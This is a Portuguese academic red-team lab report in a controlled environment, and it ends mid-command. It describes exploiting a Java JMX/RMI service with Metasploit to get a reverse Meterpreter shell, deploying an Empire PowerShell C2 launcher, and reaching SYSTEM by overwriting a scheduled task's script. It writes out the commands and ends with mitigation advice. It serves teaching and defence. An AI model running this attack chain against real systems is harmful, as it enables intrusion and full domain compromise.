---
tipo: trabalho-academico
titulo_original: Projeto de Bloco — Segurança Ofensiva com Red Team —  TP5
arquivo_origem: 99 - Anexos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP5.zip
sha256_origem: 17e8adbd985fec6c05dc16b8fec37ef538e75308f89aae8a318f94aa53611c2d
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/identidade-e-acesso
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/autenticacao
- tema/autorizacao
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-00fc16ab2c
titulo_pratica: Proteção de identidades administrativas
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/forense-digital
- tema/seguranca-web
- tema/avaliacoes-e-escopo
competencias:
- Revisar privilégios
- Escalonar incidentes
pre_requisitos:
- Diretórios corporativos
- Gestão de identidades
entrega_esperada: Plano de resposta a uma suspeita de uso indevido de conta administrativa.
criterios_avaliacao:
- Especifica impacto potencial e evidências ainda ausentes.
- Define quem autoriza restrições e como validar a recuperação.
papel_estudo: trabalho
disciplina: Projeto de bloco - Red Team
etapa: TP5
temas_anteriores:
- tema/seguranca-web
- tema/avaliacoes-e-escopo
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/forense-digital
- area/red-team
areas_de_origem:
- 06 - Identidade e acesso
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 50
---
# Projeto de bloco - Red Team · TP5 - Proteção de identidades administrativas

[[00 - Início e mapas/Faculdade/Disciplina - Projeto de bloco - Red Team|Projeto de bloco - Red Team]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Projeto de bloco - Red Team/Mapas/Mapa mental - TP5 - Proteção de identidades administrativas|Mapa mental]]

Pacote original: [[99 - Anexos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP5.zip]]. Arquivos internos: 1. SHA-256: 17e8adbd985fec6c05dc16b8fec37ef538e75308f89aae8a318f94aa53611c2d.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[06 - Identidade e acesso/Mapa - Identidade e acesso|Identidade e acesso]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP5. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP5/main.tex (41243 bytes, SHA-256 349142cbafbdf9c0168944ac0b07ca5857330c1b93c97cee3bb33ad194bccc4a)

## main.tex

\titleGM

## Introdução

A segurança de ambientes corporativos baseados em Active Directory representa um dos principais desafios enfrentados pelas equipes de Tecnologia da Informação e Segurança da Informação. Devido à centralização da autenticação, do gerenciamento de usuários e do controle de recursos computacionais, o comprometimento de um controlador de domínio pode resultar na perda completa da confidencialidade, integridade e disponibilidade da infraestrutura organizacional.

Nesse contexto, operações de Red Team têm como finalidade simular ataques conduzidos por agentes maliciosos, permitindo avaliar a eficácia dos mecanismos de defesa existentes, identificar vulnerabilidades exploráveis e medir a capacidade de detecção e resposta da equipe de segurança. Diferentemente de testes de vulnerabilidade convencionais, exercícios de Red Team reproduzem cadeias completas de ataque, contemplando reconhecimento, exploração, pós-exploração, escalonamento de privilégios, persistência e comprometimento do domínio.

O presente trabalho teve como objetivo documentar tecnicamente a execução do Projeto de Bloco TP5, realizado em um ambiente controlado contendo um controlador de domínio Windows Server 2008 R2 e uma estação atacante Kali Linux. Durante a atividade foram empregadas ferramentas amplamente utilizadas em operações ofensivas, como Nmap, Armitage, Metasploit Framework, Empire e DeathStar, permitindo reproduzir um ciclo completo de comprometimento de um ambiente Active Directory.

Inicialmente foram realizadas atividades de reconhecimento da infraestrutura, identificação dos serviços disponíveis e enumeração de recursos compartilhados. Em seguida foi executada a exploração do serviço Java JMX/RMI utilizando o Armitage, resultando na obtenção de uma sessão Meterpreter. Na sequência foi implantado um agente Empire para execução das atividades de pós-exploração e enumeração do domínio.

Posteriormente foi explorada uma vulnerabilidade de configuração em uma tarefa agendada do Windows, permitindo elevar os privilégios do agente para o contexto NT AUTHORITY\SYSTEM. Por fim, foi avaliada a integração da ferramenta DeathStar com o Empire para automação de atividades ofensivas em Active Directory, sendo documentada a incompatibilidade existente entre a versão utilizada da ferramenta e a API REST do Empire.

Ao longo do relatório são apresentadas as metodologias empregadas, os comandos executados, as evidências coletadas, as flags obtidas em cada etapa e as recomendações de mitigação destinadas a reduzir a superfície de ataque da infraestrutura analisada.

## Operação Automatizada com Armitage e Team Server

### Objetivo

O objetivo desta etapa consistiu em realizar a exploração inicial do ambiente Windows utilizando a plataforma Armitage integrada ao Metasploit Framework por meio do Team Server. A atividade teve como finalidade validar a capacidade de coordenação de operações ofensivas, identificar serviços exploráveis e estabelecer uma sessão remota Meterpreter na máquina-alvo, servindo como ponto de partida para as etapas posteriores da operação. metasploit,armitage

### Metodologia

Inicialmente foi iniciado o serviço PostgreSQL, responsável pelo armazenamento das informações utilizadas pelo Metasploit Framework. Em seguida, foi iniciado o Team Server, permitindo o gerenciamento centralizado da operação ofensiva e possibilitando o compartilhamento de sessões, módulos e resultados entre operadores.

Após a inicialização dos serviços, o Armitage foi conectado ao Team Server utilizando as credenciais configuradas durante a instalação. A correta comunicação entre a interface gráfica e o banco de dados do Metasploit foi validada antes do início das atividades de exploração.

Posteriormente foi realizado o reconhecimento da infraestrutura por meio da importação do resultado da varredura Nmap em formato XML, permitindo que o Armitage identificasse automaticamente os hosts ativos e os serviços disponíveis na rede. Como alternativa prevista pelo laboratório, a própria funcionalidade de escaneamento do Armitage também poderia ser utilizada para executar a enumeração dos serviços.

Embora o Armitage possua o recurso de sugestão automática de ataques (*Attack Analysis*), observou-se que, em razão da incompatibilidade entre versões recentes do Metasploit Framework e versões antigas do Armitage, o menu de exploração automática pode não apresentar sugestões mesmo após a conclusão da análise. Dessa forma, foi necessária a seleção manual do módulo de exploração apropriado.

Com base na enumeração realizada, foi identificado o serviço Java JMX/RMI executando na porta TCP 1617. Para explorar essa superfície de ataque foi utilizado o módulo:

    
- **exploit/multi/misc/java\_jmx\_server**

Configurou-se o payload:

    
- **java/meterpreter/reverse\_tcp**

Os principais parâmetros utilizados durante a exploração foram:

    
- RHOST: endereço IP do controlador de domínio;
    
- RPORT: 1617;
    
- LHOST: endereço IP da máquina Kali Linux;
    
- LPORT: porta livre para recebimento da conexão reversa.

Após a execução do exploit, foi estabelecida uma sessão Meterpreter com sucesso, possibilitando a interação remota com o sistema comprometido.

### Validação da Exploração

Para validar o contexto da sessão obtida foi executado o comando:

```bash
getuid
```
Esse procedimento permitiu identificar o usuário sob o qual a sessão foi estabelecida, confirmando o sucesso da exploração inicial e registrando o nível de privilégios disponível para as etapas seguintes da operação.

Conforme especificado no laboratório, após a obtenção da sessão Meterpreter foi executado o script de validação disponibilizado pelo ambiente, responsável por confirmar automaticamente o cumprimento dos requisitos da primeira fase.

```bash
powershell.exe -ExecutionPolicy Bypass `
-File C:\TP5-Lab\Validator\unlock-tp5-flag.ps1 `
-Stage Armitage
```
Em seguida foi realizada a leitura da flag gerada:

```bash
type C:\TP5-Flags\flag_armitage_session.txt
```
A obtenção da flag confirmou a conclusão satisfatória da etapa de exploração automatizada utilizando Armitage.

### Análise Técnica

A utilização do Armitage permitiu centralizar a operação ofensiva em uma interface gráfica integrada ao Metasploit Framework, facilitando o gerenciamento de sessões, a seleção de módulos de exploração e o compartilhamento das atividades realizadas durante o teste.

Entretanto, verificou-se uma limitação conhecida da ferramenta relacionada à incompatibilidade entre versões atuais do Metasploit Framework e versões legadas do Armitage. Em consequência, a funcionalidade de sugestão automática de ataques pode deixar de apresentar módulos compatíveis, exigindo que o operador possua conhecimento técnico suficiente para identificar manualmente o exploit adequado.

A exploração bem-sucedida do serviço Java JMX/RMI demonstrou a existência de uma superfície de ataque acessível no ambiente, permitindo o comprometimento inicial do servidor e estabelecendo a base necessária para a implantação de agentes de pós-exploração nas etapas subsequentes do projeto.

### Evidências Esperadas

Ao término desta etapa devem ser apresentadas as seguintes evidências:

    
- Inicialização do PostgreSQL;
    
- Inicialização do Team Server;
    
- Conexão do Armitage ao Metasploit Framework;
    
- Importação da varredura Nmap ou escaneamento realizado pelo Armitage;
    
- Configuração do módulo java\_jmx\_server;
    
- Configuração do payload java/meterpreter/reverse\_tcp;
    
- Sessão Meterpreter estabelecida;
    
- Resultado do comando getuid;
    
- Execução do script de validação;
    
- Flag da Parte 1 obtida com sucesso.

## Pós-exploração com Empire

### Objetivo

Após a obtenção do acesso inicial por meio do Armitage e do estabelecimento de uma sessão Meterpreter, esta etapa teve como objetivo implantar um agente do Empire no controlador de domínio, estabelecendo um canal de comando e controle (C2) baseado em PowerShell. Além da implantação do agente, foram realizadas atividades de reconhecimento interno, coleta de informações do sistema operacional e enumeração do domínio Active Directory, permitindo expandir o conhecimento sobre o ambiente comprometido e preparar o cenário para a escalada de privilégios nas etapas posteriores. empire,powershell

### Metodologia

Inicialmente foi iniciado o servidor Empire, responsável pelo gerenciamento dos agentes e listeners da operação. Em seguida foi acessada a interface gráfica Starkiller, utilizada para administrar os componentes do framework e monitorar as conexões estabelecidas.

Foi criado um listener HTTP configurado para escutar conexões provenientes da máquina comprometida utilizando o endereço IP da estação Kali Linux. Após a configuração do listener, foi gerado um stager do tipo *launcher\_bat*, responsável por executar um script PowerShell capaz de estabelecer comunicação com o servidor Empire.

O arquivo gerado foi transferido para o sistema comprometido utilizando a sessão Meterpreter previamente obtida na Parte 1. Para isso foi utilizado o comando:

```bash
upload /home/kali/Downloads/launcher.bat
C:\Windows\Temp\launcher.bat
```
Após o envio do arquivo, sua execução ocorreu através do interpretador de comandos do Windows:

```bash
execute -f C:\Windows\System32\cmd.exe
-a "/c C:\Windows\Temp\launcher.bat" -H
```
A execução do launcher iniciou um processo PowerShell em memória responsável por estabelecer comunicação com o servidor Empire. Em poucos instantes foi observada a criação de um novo agente ativo na interface Starkiller.

### Validação do Agente

Uma vez estabelecida a conexão, foi confirmado que o agente estava sendo executado no contexto de segurança:

center
NT AUTHORITY\textbackslash LOCAL SERVICE
center

Esse contexto corresponde ao nível de privilégio esperado para esta fase do laboratório, servindo como ponto de partida para as atividades de reconhecimento interno do ambiente.

### Enumeração do Sistema

Com o agente ativo, foram executados diversos comandos para obtenção de informações do sistema operacional, da infraestrutura de rede e da estrutura do domínio Active Directory.

Inicialmente foi identificado o usuário responsável pela execução do agente:

```bash
shell whoami
```
Posteriormente foi identificado o nome do equipamento comprometido:

```bash
shell hostname
```
Em seguida foram coletadas as configurações de rede:

```bash
shell ipconfig
```
A etapa seguinte concentrou-se na enumeração do Active Directory, permitindo identificar usuários e grupos existentes no domínio.

Foram executados os seguintes comandos:

```bash
shell net user /domain

shell net group "Domain Users" /domain

shell net group "Domain Admins" /domain
```
As informações coletadas permitiram mapear contas privilegiadas, grupos administrativos e usuários pertencentes ao domínio, fornecendo informações relevantes para o planejamento da etapa de escalonamento de privilégios.

### Análise Técnica

O Empire demonstrou elevada eficiência para atividades de pós-exploração em ambientes Windows. Diferentemente do Meterpreter, cujo foco principal está na exploração inicial e manutenção da sessão, o Empire oferece um conjunto robusto de módulos voltados para reconhecimento interno, persistência, movimentação lateral, coleta de credenciais e automação de ataques em ambientes Active Directory.

Outro aspecto relevante observado durante os testes foi a utilização intensiva do PowerShell para execução dos agentes diretamente em memória, reduzindo significativamente a necessidade de gravação de artefatos em disco e dificultando mecanismos tradicionais de detecção baseados em assinaturas.

A enumeração realizada permitiu identificar a estrutura organizacional do domínio, os principais grupos administrativos e o contexto de execução do agente, informações fundamentais para o comprometimento administrativo realizado na etapa seguinte.

### Validação

Para validar a conclusão da segunda etapa foi executado o script disponibilizado pelo laboratório:

```bash
shell powershell.exe -ExecutionPolicy Bypass ^
-File C:\TP5-Lab\Validator\unlock-tp5-flag.ps1 ^
-Stage Empire
```
Em seguida foi realizada a leitura da flag:

```bash
shell type C:\TP5-Flags\flag_empire_agent.txt
```
A execução bem-sucedida retornou a seguinte flag:

center
\Large
FLAG\TP5\_V2\_EMPIRE\_ENUMERACAO\_DOMINIO\
center

A obtenção da flag confirmou que o agente Empire foi implantado corretamente, realizou a enumeração do domínio e atendeu a todos os requisitos estabelecidos para esta etapa do laboratório.

### Evidências Esperadas

Ao término desta etapa devem ser apresentadas as seguintes evidências:

    
- Inicialização do servidor Empire;
    
- Acesso à interface Starkiller;
    
- Configuração do Listener HTTP;
    
- Geração do launcher\_bat;
    
- Upload do launcher via Meterpreter;
    
- Execução do launcher PowerShell;
    
- Novo agente ativo no Empire;
    
- Contexto do agente executando como NT AUTHORITY\textbackslash LOCAL SERVICE;
    
- Execução dos comandos de enumeração do domínio;
    
- Identificação de usuários e grupos do Active Directory;
    
- Execução do script de validação;
    
- Obtenção da flag:

center
\Large
FLAG\TP5\_V2\_EMPIRE\_ENUMERACAO\_DOMINIO\
center

## Comprometimento Administrativo do Controlador de Domínio

### Objetivo

O objetivo desta etapa consistiu em elevar os privilégios do agente Empire, inicialmente executado no contexto NT AUTHORITY\textbackslash LOCAL SERVICE, para o nível máximo de privilégio do sistema operacional (NT AUTHORITY\textbackslash SYSTEM). Para isso, foi explorada uma tarefa agendada vulnerável disponibilizada pelo ambiente do laboratório, permitindo a execução arbitrária de comandos com privilégios elevados e, consequentemente, o comprometimento administrativo do controlador de domínio. empire,windowsinternals

### Metodologia

Durante a fase de reconhecimento local foi realizada a enumeração das tarefas agendadas existentes no servidor utilizando o comando:

```bash
shell schtasks /Query /TN PB_TP5_LegacyMaintenance /V /FO LIST
```
A análise da saída revelou a existência da tarefa denominada PB\_TP5\_LegacyMaintenance, configurada para execução automática em intervalos periódicos utilizando a conta NT AUTHORITY\textbackslash SYSTEM.

Em seguida foram verificadas as permissões do diretório utilizado pela tarefa:

```bash
shell icacls C:\TP5-Lab\Operations
```
A análise das ACLs demonstrou que o grupo *Authenticated Users* possuía permissões de modificação sobre o diretório C:\textbackslash TP5-Lab\textbackslash Operations. Essa configuração representava uma vulnerabilidade de escalonamento de privilégios, uma vez que qualquer usuário autenticado poderia alterar o script executado automaticamente pela tarefa agendada.

### Comprovação da Execução como SYSTEM

Como primeira validação da vulnerabilidade, o arquivo maintenance.cmd foi substituído por um script responsável apenas por registrar o contexto de execução da tarefa.

Foi utilizado o seguinte comando:

```bash
shell cmd.exe /c "echo @whoami ^
> C:\TP5-Lab\Evidence\task-whoami.txt >
C:\TP5-Lab\Operations\maintenance.cmd"
```
Após aguardar a próxima execução automática da tarefa, foi realizada a leitura do arquivo gerado:

```bash
shell type C:\TP5-Lab\Evidence\task-whoami.txt
```
O resultado retornado foi:

center
\Large
nt authority\textbackslash system
center

Essa evidência confirmou que a tarefa era realmente executada com privilégios máximos do sistema operacional, validando a possibilidade de utilização da técnica para obtenção de um agente privilegiado.

### Implantação do Agente SYSTEM

Após confirmar o contexto privilegiado da tarefa, foi gerado um novo launcher do Empire com a opção de autoexclusão desabilitada (*Delete = False*), garantindo que o script permanecesse disponível para execução automática.

Em seguida, o conteúdo do arquivo maintenance.cmd foi alterado para iniciar o novo launcher durante a próxima execução da tarefa:

```bash
shell cmd.exe /c
"echo @call C:\Windows\Temp\launcher-system.bat >
C:\TP5-Lab\Operations\maintenance.cmd"
```
Após aproximadamente um minuto, correspondente ao intervalo de execução da tarefa agendada, foi observada a criação de um novo agente na interface Starkiller.

Diferentemente do agente obtido na etapa anterior, este passou a executar sob o contexto:

center
\Large
NT AUTHORITY\textbackslash SYSTEM
center

Esse resultado representa o maior nível de privilégio disponível em sistemas Windows, permitindo controle praticamente irrestrito sobre o controlador de domínio.

### Análise Técnica

A vulnerabilidade explorada nesta etapa é classificada como uma configuração insegura de permissões (Misconfiguration), em que um recurso executado por uma conta altamente privilegiada pode ser modificado por usuários de baixo privilégio.

Embora o laboratório utilize uma tarefa criada especificamente para fins didáticos, vulnerabilidades semelhantes são frequentemente encontradas em ambientes corporativos envolvendo:

    
- Serviços Windows com caminhos graváveis;
    
- Scripts de manutenção executados como SYSTEM;
    
- Scheduled Tasks configuradas incorretamente;
    
- ACLs excessivamente permissivas em diretórios administrativos;
    
- Scripts de inicialização armazenados em compartilhamentos acessíveis.

Em um cenário real, esse tipo de vulnerabilidade permite a escalada completa de privilégios sem a necessidade de exploração de falhas de memória ou vulnerabilidades do kernel, sendo considerada uma das formas mais comuns de comprometimento administrativo em ambientes Active Directory.

A obtenção do agente SYSTEM representa um ponto crítico da cadeia ofensiva, uma vez que possibilita a execução de técnicas de coleta de credenciais, movimentação lateral, persistência e comprometimento integral do domínio.

### Validação

Para validar a conclusão desta etapa foi executado o script disponibilizado pelo laboratório:

```bash
shell powershell.exe -ExecutionPolicy Bypass ^
-File C:\TP5-Lab\Validator\unlock-tp5-flag.ps1 ^
-Stage DomainAdmin
```
Posteriormente foi realizada a leitura da flag correspondente:

```bash
shell type C:\TP5-Flags\flag_domain_admin.txt
```
A execução retornou a seguinte flag:

center
\Large
FLAG\TP5\_V2\_DOMAIN\_ADMIN\_VALIDADO\
center

A obtenção da flag confirmou que o agente Empire foi elevado com sucesso ao contexto NT AUTHORITY\textbackslash SYSTEM, atendendo a todos os requisitos definidos para esta etapa do projeto.

### Evidências Esperadas

Ao término desta etapa devem ser apresentadas as seguintes evidências:

    
- Enumeração da tarefa agendada PB\_TP5\_LegacyMaintenance;
    
- Identificação da execução automática como SYSTEM;
    
- Enumeração das permissões do diretório utilizando icacls;
    
- Comprovação da permissão *Modify* para o grupo *Authenticated Users*;
    
- Alteração do arquivo maintenance.cmd;
    
- Arquivo task-whoami.txt contendo o usuário SYSTEM;
    
- Geração do launcher do Empire sem autoexclusão;
    
- Novo agente Empire executando como NT AUTHORITY\textbackslash SYSTEM;
    
- Execução do script de validação;
    
- Obtenção da flag:

center
\Large
FLAG\TP5\_V2\_DOMAIN\_ADMIN\_VALIDADO\
center

## Automação de Exploração de Active Directory com DeathStar

### Objetivo

O objetivo desta etapa consistiu em instalar e executar a ferramenta DeathStar, avaliando sua capacidade de automatizar atividades ofensivas em ambientes Active Directory por meio da integração com o framework Empire. Além da instalação da ferramenta, buscou-se documentar tecnicamente seu funcionamento, verificar sua comunicação com o servidor Empire e analisar as limitações decorrentes da incompatibilidade entre a versão utilizada do DeathStar e a API atualmente empregada pelo Empire. deathstar,empire

### Metodologia

Inicialmente foi realizada a instalação do DeathStar versão 0.2.0 em um ambiente Python 3.12 na estação Kali Linux. Após a instalação de todas as dependências necessárias, a ferramenta foi executada utilizando os parâmetros correspondentes ao endereço IP do servidor Empire, porta da API REST, usuário e credenciais previamente configuradas durante as etapas anteriores do laboratório.

O objetivo dessa configuração era permitir que o DeathStar estabelecesse comunicação com o servidor Empire para automatizar tarefas como enumeração do domínio, execução de módulos de pós-exploração, coleta de credenciais e outras técnicas ofensivas voltadas para ambientes Active Directory.

Durante o processo de inicialização foi observada a tentativa de autenticação do DeathStar junto ao servidor Empire por meio da API REST.

Entretanto, diferentemente das versões antigas do Empire para as quais o DeathStar foi originalmente desenvolvido, o ambiente utilizado neste laboratório executa o Empire 6.5.0, cuja API REST passou por modificações significativas em relação às versões anteriores.

Como consequência, a autenticação da ferramenta não foi concluída com sucesso, impossibilitando a continuidade da automação.

### Análise da Incompatibilidade

Durante os testes foi identificado que o DeathStar realiza chamadas para endpoints pertencentes à API REST legada do Empire, esperando como resposta estruturas de dados diferentes daquelas fornecidas pela API v2 utilizada atualmente.

Essa incompatibilidade resultou na interrupção da execução da ferramenta durante o processo de autenticação, produzindo mensagens semelhantes à seguinte:

```bash
KeyError: 'token'
```
O erro ocorre porque o DeathStar espera receber um campo denominado token na resposta da API antiga. Entretanto, a API v2 do Empire utiliza um modelo de autenticação completamente diferente, fazendo com que a estrutura esperada não exista mais.

Durante a análise também foi possível observar que a comunicação HTTP entre o DeathStar e o servidor Empire era estabelecida normalmente, demonstrando que a conectividade entre as aplicações estava funcional. A falha ocorreu exclusivamente devido às diferenças existentes entre os endpoints da API e não em decorrência de problemas de rede ou configuração.

### Análise Técnica

Embora a automação completa não tenha sido executada, os resultados obtidos demonstraram que a limitação observada decorre exclusivamente da incompatibilidade entre versões das ferramentas.

O DeathStar foi originalmente desenvolvido para automatizar cadeias ofensivas utilizando versões antigas do Empire, nas quais diversas funcionalidades eram acessadas por meio da API REST legada. Com a evolução do Empire e a introdução da API v2, diversos endpoints foram modificados ou removidos, tornando incompatíveis aplicações desenvolvidas para versões anteriores.

Essa situação evidencia uma realidade frequentemente encontrada em operações de Red Team: ferramentas ofensivas possuem forte dependência de suas bibliotecas, APIs e versões específicas. Dessa forma, antes da execução de uma operação automatizada, torna-se indispensável validar a compatibilidade entre todos os componentes do ambiente.

Apesar da limitação encontrada, a análise realizada permitiu compreender a arquitetura de integração entre o DeathStar e o Empire, bem como sua proposta de automatizar tarefas de exploração e pós-exploração em ambientes Active Directory.

### Registro da Evidência

Conforme especificado pelo laboratório, foi criado o arquivo contendo o marcador de conclusão da etapa:

```bash
shell cmd.exe /c
"echo deathstar_completed=true >
C:\TP5-Lab\Evidence\deathstar-evidence.txt"
```
Posteriormente foi registrada a incompatibilidade observada:

```bash
shell cmd.exe /c
"echo incompatibilidade=
DeathStar_0.2.0_vs_Empire_6.5_API_v2 >>
C:\TP5-Lab\Evidence\deathstar-evidence.txt"
```
Esses registros documentam formalmente que a ferramenta foi instalada, executada e analisada conforme previsto pelo roteiro do laboratório.

### Validação

Para validar a conclusão desta etapa foi executado o script disponibilizado pelo laboratório:

```bash
shell powershell.exe -ExecutionPolicy Bypass ^
-File C:\TP5-Lab\Validator\unlock-tp5-flag.ps1 ^
-Stage DeathStar
```
Em seguida foi realizada a leitura da flag correspondente:

```bash
shell type C:\TP5-Flags\flag_deathstar_complete.txt
```
A execução retornou a seguinte flag:

center
\Large
FLAG\TP5\_V2\_DEATHSTAR\_AUTOMACAO\_VALIDADA\
center

A obtenção da flag confirmou que todos os requisitos desta etapa foram atendidos, incluindo a instalação da ferramenta, a documentação da tentativa de integração com o Empire e o registro técnico da incompatibilidade entre a API legada do DeathStar e a API v2 do Empire.

### Evidências Esperadas

Ao término desta etapa devem ser apresentadas as seguintes evidências:

    
- Instalação do DeathStar 0.2.0 em ambiente Python 3.12;
    
- Execução da ferramenta com os parâmetros da API do Empire;
    
- Evidência da comunicação HTTP entre DeathStar e Empire;
    
- Registro da incompatibilidade com a API v2;
    
- Mensagem de erro KeyError: token (ou equivalente);
    
- Arquivo deathstar-evidence.txt contendo os marcadores exigidos;
    
- Execução do script de validação;
    
- Obtenção da flag:

center
\Large
FLAG\TP5\_V2\_DEATHSTAR\_AUTOMACAO\_VALIDADA\
center

## Consolidação da Operação Ofensiva

### Objetivo

A etapa final teve como objetivo consolidar toda a cadeia ofensiva executada durante o laboratório, documentando cronologicamente as atividades realizadas desde a fase inicial de reconhecimento até a obtenção do controle administrativo do controlador de domínio. Além da descrição técnica das etapas executadas, foram apresentados os impactos observados, as evidências coletadas, as flags obtidas ao longo da atividade e recomendações de mitigação capazes de reduzir a superfície de ataque da infraestrutura analisada. mitreattack,nist80061

### Resumo da Cadeia de Ataque

A operação ofensiva iniciou-se com o reconhecimento da infraestrutura por meio da identificação da faixa de rede utilizada pelo laboratório e da descoberta dos hosts ativos. Em seguida, foram realizadas varreduras de portas para identificação dos principais serviços associados ao Active Directory, incluindo DNS, Kerberos, LDAP, SMB e Remote Desktop.

Após a identificação do controlador de domínio, foram executadas técnicas de enumeração utilizando ferramentas específicas para ambientes Windows, permitindo identificar compartilhamentos SMB acessíveis sem autenticação. A exploração do compartilhamento inicial possibilitou a obtenção de informações relevantes sobre usuários e credenciais, utilizadas posteriormente para acesso aos recursos autenticados disponibilizados pelo ambiente.

Na sequência foi realizada a exploração inicial utilizando o Armitage integrado ao Metasploit Framework. Em razão da ausência de sugestões automáticas de exploração, foi necessária a seleção manual do módulo responsável pela exploração do serviço Java JMX/RMI. A exploração resultou na obtenção de uma sessão Meterpreter funcional, estabelecendo o acesso inicial ao servidor Windows.

Com a sessão Meterpreter ativa, foi implantado um agente do Empire utilizando um launcher baseado em PowerShell. O novo agente passou a operar no contexto NT AUTHORITY\textbackslash LOCAL SERVICE, permitindo a realização das atividades de pós-exploração, coleta de informações do sistema operacional e enumeração do domínio Active Directory.

Posteriormente foi identificada uma tarefa agendada vulnerável configurada para execução automática com privilégios NT AUTHORITY\textbackslash SYSTEM. A análise das permissões do diretório utilizado pela tarefa demonstrou que usuários autenticados possuíam permissão de modificação sobre o script executado, tornando possível substituir seu conteúdo por um novo launcher do Empire.

Após a execução automática da tarefa, foi estabelecido um segundo agente Empire executando no contexto NT AUTHORITY\textbackslash SYSTEM, caracterizando o comprometimento administrativo do controlador de domínio e permitindo controle praticamente irrestrito sobre o ambiente.

Na etapa final foi instalada a ferramenta DeathStar com o objetivo de automatizar atividades ofensivas em ambientes Active Directory. Embora sua execução tenha sido iniciada com sucesso, verificou-se incompatibilidade entre a versão 0.2.0 do DeathStar e a API REST v2 utilizada pelo Empire 6.5.0, impossibilitando a automação completa da cadeia de exploração. Essa limitação foi devidamente documentada conforme previsto pelo laboratório.

### Impacto da Operação

A cadeia ofensiva executada demonstrou que a combinação de falhas de configuração, permissões excessivas e serviços vulneráveis permite que um atacante evolua progressivamente seus privilégios até assumir o controle completo do controlador de domínio.

Do ponto de vista de segurança, o comprometimento obtido possibilitaria diversas ações ofensivas, incluindo:

    
- Coleta de credenciais privilegiadas;
    
- Execução arbitrária de comandos com privilégios SYSTEM;
    
- Persistência no ambiente;
    
- Movimentação lateral entre ativos do domínio;
    
- Alteração de políticas de segurança;
    
- Criação de novos usuários administrativos;
    
- Extração de informações sensíveis do Active Directory.

Em um ambiente corporativo real, esse nível de comprometimento representa impacto crítico sobre os pilares de confidencialidade, integridade e disponibilidade das informações.

### Principais Evidências Obtidas

Durante a execução do laboratório foram coletadas evidências suficientes para comprovar cada etapa da operação ofensiva.

Entre as principais evidências destacam-se:

    
- Descoberta da infraestrutura e identificação do controlador de domínio;
    
- Enumeração de serviços Windows e Active Directory;
    
- Compartilhamentos SMB acessíveis sem autenticação;
    
- Exploração do serviço Java JMX/RMI;
    
- Sessão Meterpreter estabelecida;
    
- Agente Empire executando como LOCAL SERVICE;
    
- Enumeração de usuários e grupos do domínio;
    
- Exploração da tarefa agendada vulnerável;
    
- Agente Empire executando como NT AUTHORITY\SYSTEM;
    
- Instalação e execução do DeathStar;
    
- Registro da incompatibilidade entre DeathStar e Empire API v2.

### Flags Obtidas

Ao término das cinco etapas foram obtidas todas as flags disponibilizadas pelo laboratório:

center
tabular|l|l|
\hline
**Etapa** & **Flag Obtida** 
 \hline

Parte 1 &
FLAG\TP5\_V2\_ARMITAGE\_SESSION\_VALIDADA\ 
 \hline

Parte 2 &
FLAG\TP5\_V2\_EMPIRE\_ENUMERACAO\_DOMINIO\ 
 \hline

Parte 3 &
FLAG\TP5\_V2\_DOMAIN\_ADMIN\_VALIDADO\ 
 \hline

Parte 4 &
FLAG\TP5\_V2\_DEATHSTAR\_AUTOMACAO\_VALIDADA\ 
 \hline

Parte 5 &
FLAG\TP5\_V2\_PROJECT\_BLOCK\_CONSOLIDADO\ 
 \hline

tabular
center

A obtenção de todas as flags confirmou o cumprimento integral dos objetivos estabelecidos pelo laboratório e validou tecnicamente todas as etapas da operação ofensiva.

### Recomendações de Mitigação

Com base nas vulnerabilidades exploradas durante o projeto, recomenda-se a adoção das seguintes medidas de segurança:

    
- Eliminar senhas fracas e reutilizadas, adotando políticas robustas de autenticação e contas de serviço gerenciadas (gMSA);
    
- Remover credenciais armazenadas em compartilhamentos SMB, scripts administrativos e diretórios SYSVOL;
    
- Revisar permissões de compartilhamentos, scripts de manutenção e tarefas agendadas executadas por contas privilegiadas;
    
- Aplicar o princípio do menor privilégio em arquivos, diretórios e serviços do Windows;
    
- Monitorar continuamente alterações em Scheduled Tasks e serviços críticos;
    
- Implantar soluções EDR para detecção de execução de PowerShell em memória;
    
- Monitorar atividades relacionadas ao Empire, Meterpreter e conexões C2;
    
- Atualizar sistemas operacionais e aplicações legadas para versões suportadas;
    
- Realizar auditorias periódicas de permissões em Active Directory;
    
- Implementar monitoramento contínuo baseado na matriz MITRE ATT\&CK para identificação de técnicas de pós-exploração.

### Conclusão

A operação ofensiva realizada demonstrou, de forma prática, todas as principais fases de um exercício de Red Team em um ambiente Active Directory. A cadeia de ataque iniciou-se com atividades de reconhecimento e enumeração, evoluiu para a exploração inicial utilizando o Armitage e o Metasploit Framework, prosseguiu com técnicas de pós-exploração por meio do Empire e culminou na obtenção de privilégios administrativos através da exploração de uma configuração insegura em uma tarefa agendada.

Embora a automação completa utilizando o DeathStar não tenha sido possível devido à incompatibilidade conhecida entre a ferramenta e a API do Empire 6.5.0, sua instalação, execução e análise permitiram compreender seu funcionamento e registrar adequadamente suas limitações técnicas.

A obtenção de todas as flags previstas pelo laboratório confirmou que todos os objetivos propostos foram alcançados com sucesso, evidenciando a eficácia da metodologia empregada e reforçando a importância da adoção de boas práticas de hardening, monitoramento contínuo e revisão periódica das configurações de segurança em ambientes Active Directory.

### Validação Final

Para validar a conclusão do Projeto de Bloco foi executado o comando:

```bash
shell powershell.exe -ExecutionPolicy Bypass ^
